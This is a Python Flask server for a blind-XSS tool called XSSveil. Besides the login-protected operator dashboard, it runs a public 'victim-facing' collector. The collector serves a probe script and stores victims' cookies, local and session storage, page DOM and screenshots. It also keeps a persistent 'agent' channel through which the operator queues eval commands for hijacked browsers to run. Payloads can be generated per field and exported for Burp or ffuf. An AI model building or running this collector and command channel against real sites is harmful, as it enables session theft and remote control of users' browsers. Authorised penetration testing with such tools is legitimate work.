"""XSSveil - blind XSS detection tool - Flask backend + interact.sh poller.

Two network surfaces on two ports (one Flask app, state shared in-process):
  OPERATOR  (default 127.0.0.1:5050) - the dashboard + /api/*, behind a login.
  COLLECTOR (default 0.0.0.0:5051)   - victim-facing /collect, /agent/*, probe.
Operator routes are refused on the collector port and vice-versa, so exposing
the collector to the internet never exposes the console.

Run:  python3 server.py           (login password printed at startup, or set BX_PASSWORD)
"""

import functools
import hmac
import json
import os
import re
import secrets
import threading
import time
import urllib.parse

from flask import (Flask, abort, jsonify, redirect, render_template, request,
                   Response, send_from_directory, session)

import agent as agentjs
import collector
import db
import netutil
import notifications
import payloads
import sessions
from interactsh_client import InteractshClient

app = Flask(__name__)
app.secret_key = os.environ.get("BX_SECRET") or secrets.token_hex(32)
app.config.update(
    SESSION_COOKIE_HTTPONLY=True,
    SESSION_COOKIE_SAMESITE="Strict",   # blocks cross-site CSRF on operator routes
    MAX_CONTENT_LENGTH=8 * 1024 * 1024,  # 8 MB cap: bounds /collect DB-bloat/DoS
)

# --- config / ports -------------------------------------------------------
OPERATOR_PORT = int(os.environ.get("BX_OPERATOR_PORT", "5050"))
COLLECTOR_PORT = int(os.environ.get("BX_COLLECTOR_PORT", "5051"))
# Operator login password. If unset, one is generated and printed at startup.
PASSWORD = os.environ.get("BX_PASSWORD") or secrets.token_urlsafe(12)
_PW_GENERATED = "BX_PASSWORD" not in os.environ

# Victim-facing paths served ONLY on the collector port, never behind auth.
COLLECTOR_PREFIXES = ("/collect", "/agent", "/probe.js", "/html2canvas.js")


def _is_collector_path(path):
    return any(path == p or path.startswith(p) for p in COLLECTOR_PREFIXES)


@app.before_request
def _guard():
    """Enforce the port split + operator authentication."""
    path = request.path
    on_collector_port = request.environ.get("SERVER_PORT") == str(COLLECTOR_PORT)
    collector_path = _is_collector_path(path)

    # 1) Network split: keep the two surfaces from bleeding across ports.
    if on_collector_port and not collector_path:
        abort(404)                       # no dashboard/API on the public port
    if (not on_collector_port) and collector_path:
        abort(404)                       # no victim endpoints on the operator port

    # 2) Auth: collector paths are public by necessity; everything else is gated.
    if collector_path:
        return
    if path == "/login" or path.startswith("/static/"):
        return
    if not session.get("auth"):
        if path.startswith("/api/"):
            return jsonify({"error": "unauthorized"}), 401
        return redirect("/login")


# --- global session state -------------------------------------------------
STATE = {"client": None, "server": "oast.fun", "polling": False, "last_poll": None,
         "error": None, "collector_url": ""}
_POLL_LOCK = threading.Lock()


def _extract_token(full_host):
    """A callback host looks like:  <20-char-corr-id><field-token>.oast.fun
    Strip the 20-char session prefix from the first DNS label -> field token."""
    if not full_host:
        return None
    label = full_host.split(".")[0].lower()
    cid = STATE["client"].correlation_id if STATE["client"] else ""
    if cid and label.startswith(cid):
        return label[len(cid):] or None
    return None


def _parse_raw(interaction):
    """Pull exec_url / user-agent / referer out of a raw HTTP request.
    interact.sh gives raw-request for HTTP; DNS has none (that's fine —
    the injection point still comes from the token in the hostname)."""
    raw = interaction.get("raw-request", "") or ""
    exec_url = ua = ref = ""

    # Our JS beacon sends ?u=<location.href>&r=<referrer>&t=<title>
    m = re.search(r"[?&]u=([^&\s]+)", raw)
    if m:
        exec_url = urllib.parse.unquote(m.group(1))
    m = re.search(r"[?&]r=([^&\s]+)", raw)
    if m:
        ref = urllib.parse.unquote(m.group(1))
    # Fallback to HTTP headers
    if not ua:
        m = re.search(r"User-Agent:\s*(.+)", raw, re.I)
        ua = m.group(1).strip() if m else ""
    if not ref:
        m = re.search(r"Referer:\s*(.+)", raw, re.I)
        ref = m.group(1).strip() if m else ""
    return exec_url, ua, ref


def _filtered_out(exec_url, remote_addr, referer=""):
    """ezXSS-style block / whitelist noise control.
    Returns True if this report should be DROPPED."""
    s = db.get_settings()
    hay = f"{exec_url or ''} {referer or ''}".lower()
    for b in s.get("block_domains", []):
        if b.strip() and b.strip().lower() in hay:
            return True
    for ip in s.get("block_ips", []):
        if ip.strip() and ip.strip() == (remote_addr or ""):
            return True
    wl = [w.strip().lower() for w in s.get("whitelist_domains", []) if w.strip()]
    if wl and not any(w in hay for w in wl):
        return True  # whitelist set and no match -> drop
    return False


def _handle(interaction):
    full_host = interaction.get("full-id") or interaction.get("full-id", "")
    # interact.sh field name is 'full-id' for the full host in newer builds;
    # older use 'host'. Cover both.
    full_host = full_host or interaction.get("host", "")
    token = _extract_token(full_host)
    exec_url, ua, ref = _parse_raw(interaction)
    row = {
        "token": token,
        "protocol": interaction.get("protocol", "").upper(),
        "remote_addr": interaction.get("remote-address", ""),
        "exec_url": exec_url,
        "user_agent": ua,
        "referer": ref,
        "raw": json.dumps(interaction)[:8000],
        "unique_id": interaction.get("unique-id")
        or f"{full_host}:{interaction.get('timestamp','')}",
    }
    if _filtered_out(exec_url, row["remote_addr"], ref):
        return False
    is_new = db.add_interaction(row)
    if is_new:
        inj = db.injection_for(token) if token else None
        notifications.notify(db.get_settings(), {
            "token": token, "field": inj["field"] if inj else None,
            "exec_url": exec_url, "protocol": row["protocol"],
            "remote_addr": row["remote_addr"], "has_capture": False,
        })
    return is_new


def _poll_loop():
    while STATE["polling"]:
        try:
            with _POLL_LOCK:
                items = STATE["client"].poll()
            for it in items:
                _handle(it)
            STATE["last_poll"] = time.time()
            STATE["error"] = None
        except Exception as e:  # keep the loop alive
            STATE["error"] = str(e)
        time.sleep(5)


# --- auth -----------------------------------------------------------------
_LOGIN_HTML = """<!doctype html><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1">
<title>Sign in · XSSveil</title>
<style>
body{margin:0;height:100vh;display:grid;place-items:center;background:#0b0f19;
 font-family:ui-sans-serif,system-ui,sans-serif;color:#e7ecf3}
.box{background:#111725;border:1px solid #232c3d;border-radius:14px;padding:32px;width:320px;
 box-shadow:0 12px 32px rgba(0,0,0,.5)}
h1{font-size:17px;margin:0 0 4px;display:flex;gap:9px;align-items:center}
p{color:#6b7688;font-size:12.5px;margin:0 0 20px}
input{width:100%;box-sizing:border-box;background:#0e1420;border:1px solid #303a4f;color:#e7ecf3;
 border-radius:8px;padding:10px 12px;font:inherit;margin-bottom:12px}
button{width:100%;background:#6366f1;color:#fff;border:0;border-radius:8px;padding:11px;
 font-weight:600;font-size:14px;cursor:pointer}
.err{color:#f47066;font-size:12.5px;margin-bottom:12px;__ERRVIS__}
</style>
<form class=box method=post>
 <h1>🛡️ XSSveil</h1>
 <p>Operator sign-in</p>
 <div class=err>Invalid password.</div>
 <input type=password name=password placeholder=Password autofocus autocomplete=current-password>
 <button>Sign in</button>
</form>"""


@app.route("/login", methods=["GET", "POST"])
def login():
    err = False
    if request.method == "POST":
        supplied = (request.form.get("password") or "")
        # constant-time comparison avoids leaking the password via timing
        if hmac.compare_digest(supplied, PASSWORD):
            session["auth"] = True
            session.permanent = False
            return redirect("/")
        err = True
    html = _LOGIN_HTML.replace("__ERRVIS__", "" if err else "display:none")
    return Response(html, mimetype="text/html")


@app.route("/logout")
def logout():
    session.clear()
    return redirect("/login")


# --- routes ---------------------------------------------------------------
@app.route("/")
def index():
    return render_template("index.html")


@app.route("/api/session", methods=["POST"])
def start_session():
    server = (request.json or {}).get("server", "oast.fun").strip()
    token = (request.json or {}).get("token", "").strip()
    STATE["collector_url"] = (request.json or {}).get("collector_url", "").strip()
    # tear down any prior session
    if STATE["client"]:
        STATE["polling"] = False
        STATE["client"].deregister()
    client = InteractshClient(server=server, token=token)
    try:
        client.register()
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)}), 502
    STATE.update(client=client, server=server, polling=True, error=None)
    threading.Thread(target=_poll_loop, daemon=True).start()
    return jsonify({"ok": True, "domain": client.domain,
                    "correlation_id": client.correlation_id})


@app.route("/api/session", methods=["GET"])
def session_status():
    c = STATE["client"]
    return jsonify({
        "active": bool(c),
        "domain": c.domain if c else None,
        "correlation_id": c.correlation_id if c else None,
        "polling": STATE["polling"],
        "last_poll": STATE["last_poll"],
        "error": STATE["error"],
    })


@app.route("/api/contexts")
def contexts():
    return jsonify(payloads.contexts())


@app.route("/api/generate", methods=["POST"])
def generate():
    """Generate per-field payloads for a target/field and persist injection ctx."""
    if not STATE["client"]:
        return jsonify({"ok": False, "error": "no active session"}), 400
    body = request.json or {}
    target = body.get("target_url", "").strip()
    field = body.get("field", "").strip() or "unnamed-field"
    note = body.get("note", "").strip()
    only = body.get("context")  # optional single context

    host_for = STATE["client"].field_host
    if only:
        one = payloads.build_for_context(host_for, only)
        items = [one] if one else []
    else:
        items = payloads.build(host_for, collector_url=STATE["collector_url"] or None)

    for it in items:
        # tag each payload's field with the human field name for readability
        db.add_injection(it["token"], target, f"{field} [{it['context']}]",
                          it["context"], it["payload"], note)
    return jsonify({"ok": True, "payloads": items})


@app.route("/api/injections")
def injections():
    return jsonify(db.list_injections())


@app.route("/api/interactions")
def interactions():
    return jsonify(db.list_interactions())


@app.route("/api/stream")
def stream():
    """Server-sent events: push the interactions table on change."""
    def gen():
        last = -1
        while True:
            data = db.list_interactions()
            if len(data) != last:
                last = len(data)
                yield f"data: {json.dumps(data)}\n\n"
            time.sleep(2)
    return Response(gen(), mimetype="text/event-stream")


# --- collector (XSSHunter-style screenshot + DOM capture) -----------------
def _cors(resp):
    resp.headers["Access-Control-Allow-Origin"] = "*"
    resp.headers["Access-Control-Allow-Headers"] = "Content-Type"
    return resp


@app.route("/probe.js")
def probe_js():
    """Served to the victim browser; gathers evidence and POSTs to /collect."""
    token = request.args.get("t", "")
    base = STATE["collector_url"] or request.url_root.rstrip("/")
    custom = db.get_settings().get("custom_js", "")
    js = collector.probe_js(base, token, custom_js=custom)
    return _cors(Response(js, mimetype="application/javascript"))


@app.route("/html2canvas.js")
def html2canvas_js():
    return _cors(send_from_directory("static", "html2canvas.js",
                                     mimetype="application/javascript"))


@app.route("/collect", methods=["POST", "OPTIONS"])
def collect():
    if request.method == "OPTIONS":
        return _cors(Response(""))
    d = request.get_json(force=True, silent=True) or {}
    remote = request.headers.get("X-Forwarded-For", request.remote_addr)
    if _filtered_out(d.get("url"), remote, d.get("referer")):
        return _cors(jsonify({"ok": True, "filtered": True}))
    cap_id = db.add_capture({
        "token": d.get("token"),
        "exec_url": d.get("url"),
        "referer": d.get("referer"),
        "cookies": d.get("cookies"),
        "local_storage": d.get("local_storage"),
        "session_storage": d.get("session_storage"),
        "dom": d.get("dom"),
        "screenshot": d.get("screenshot"),
        "user_agent": d.get("user_agent"),
        "remote_addr": request.headers.get("X-Forwarded-For", request.remote_addr),
    })
    # Record a synthetic interaction so a capture alone still surfaces a hit.
    is_new = db.add_interaction({
        "token": d.get("token"), "protocol": "HTTP", "remote_addr": remote,
        "exec_url": d.get("url"), "user_agent": d.get("user_agent"),
        "referer": d.get("referer"), "raw": "",
        "unique_id": f"capture-{cap_id}",
    })
    if is_new:
        inj = db.injection_for(d.get("token")) if d.get("token") else None
        notifications.notify(db.get_settings(), {
            "token": d.get("token"), "field": inj["field"] if inj else None,
            "exec_url": d.get("url"), "protocol": "HTTP",
            "remote_addr": remote, "has_capture": True,
        })
    return _cors(jsonify({"ok": True, "id": cap_id}))


# --- persistent session reverse proxy -------------------------------------
@app.route("/agent.js")
def agent_js():
    token = request.args.get("t", "")
    base = STATE["collector_url"] or request.url_root.rstrip("/")
    return _cors(Response(agentjs.agent_js(base, token),
                          mimetype="application/javascript"))


@app.route("/agent/poll")
def agent_poll():
    """Victim heartbeat: register/refresh session, hand back queued commands."""
    sid = request.args.get("sid", "")
    if not sid:
        return _cors(jsonify([]))
    remote = request.headers.get("X-Forwarded-For", request.remote_addr)
    sessions.touch(sid, token=request.args.get("t"),
                   url=request.args.get("url"), ip=remote,
                   ua=request.headers.get("User-Agent"))
    return _cors(jsonify(sessions.pop_commands(sid)))


@app.route("/agent/result", methods=["POST", "OPTIONS"])
def agent_result():
    if request.method == "OPTIONS":
        return _cors(Response(""))
    res = request.get_json(force=True, silent=True) or {}
    sessions.store_result(res.get("sid"), res)   # verifies sid owns the command
    return _cors(jsonify({"ok": True}))


@app.route("/api/sessions")
def api_sessions():
    out = []
    for s in sessions.list_sessions():
        s["is_internal"] = netutil.is_internal(s.get("ip"))
        inj = db.injection_for(s["token"]) if s.get("token") else None
        s["field"] = inj["field"] if inj else None
        out.append(s)
    return jsonify(out)


@app.route("/api/sessions/<sid>/cmd", methods=["POST"])
def api_session_cmd(sid):
    """Operator enqueues a command. Body: {type, code?/url?}."""
    body = request.json or {}
    cid = sessions.enqueue(sid, {
        "type": body.get("type", "eval"),
        "code": body.get("code", ""),
        "url": body.get("url", ""),
    })
    return jsonify({"ok": True, "id": cid})


@app.route("/api/sessions/<sid>/history")
def api_session_history(sid):
    return jsonify(sessions.get_history(sid))


@app.route("/api/cmd/<cid>")
def api_cmd(cid):
    return jsonify(sessions.get_result(cid) or {"pending": True})


@app.route("/api/settings", methods=["GET", "POST"])
def settings():
    if request.method == "POST":
        db.save_settings(request.json or {})
        return jsonify({"ok": True})
    return jsonify(db.get_settings())


@app.route("/api/stats")
def stats():
    return jsonify(db.stats())


@app.route("/api/export")
def export():
    """Export generated payloads for injection tooling.
      fmt=burp -> newline-separated payloads (Burp Intruder / ffuf wordlist)
      fmt=csv  -> token,context,target,field,payload (ZAP / spreadsheets)"""
    fmt = request.args.get("fmt", "burp")
    injs = db.list_injections()
    if fmt == "csv":
        import csv
        import io
        buf = io.StringIO()
        w = csv.writer(buf)
        w.writerow(["token", "context", "target_url", "field", "payload"])
        for j in injs:
            w.writerow([j["token"], j["context"], j["target_url"],
                        j["field"], j["payload"]])
        return Response(buf.getvalue(), mimetype="text/csv",
                        headers={"Content-Disposition":
                                 "attachment; filename=blindxss_payloads.csv"})
    # default: raw payloads, one per line
    body = "\n".join(j["payload"] for j in injs)
    return Response(body, mimetype="text/plain",
                    headers={"Content-Disposition":
                             "attachment; filename=blindxss_payloads.txt"})


@app.route("/api/capture/<int:cap_id>")
def capture(cap_id):
    c = db.get_capture(cap_id)
    if not c:
        return jsonify({"error": "not found"}), 404
    return jsonify(c)


def _banner():
    line = "=" * 62
    print(f"\n{line}\n  XSSveil · Blind XSS Console")
    print(f"  Operator  : http://127.0.0.1:{OPERATOR_PORT}/   (dashboard, login)")
    print(f"  Collector : http://0.0.0.0:{COLLECTOR_PORT}/     (victim-facing, public)")
    if _PW_GENERATED:
        print(f"\n  Login password (generated): {PASSWORD}")
        print("  Set BX_PASSWORD to choose your own; BX_SECRET to persist logins.")
    print(f"{line}\n")


if __name__ == "__main__":
    from werkzeug.serving import make_server
    db.init()
    _banner()
    # Operator surface on loopback only; collector surface public.
    op = make_server("127.0.0.1", OPERATOR_PORT, app, threaded=True)
    col = make_server("0.0.0.0", COLLECTOR_PORT, app, threaded=True)
    threading.Thread(target=col.serve_forever, daemon=True).start()
    op.serve_forever()
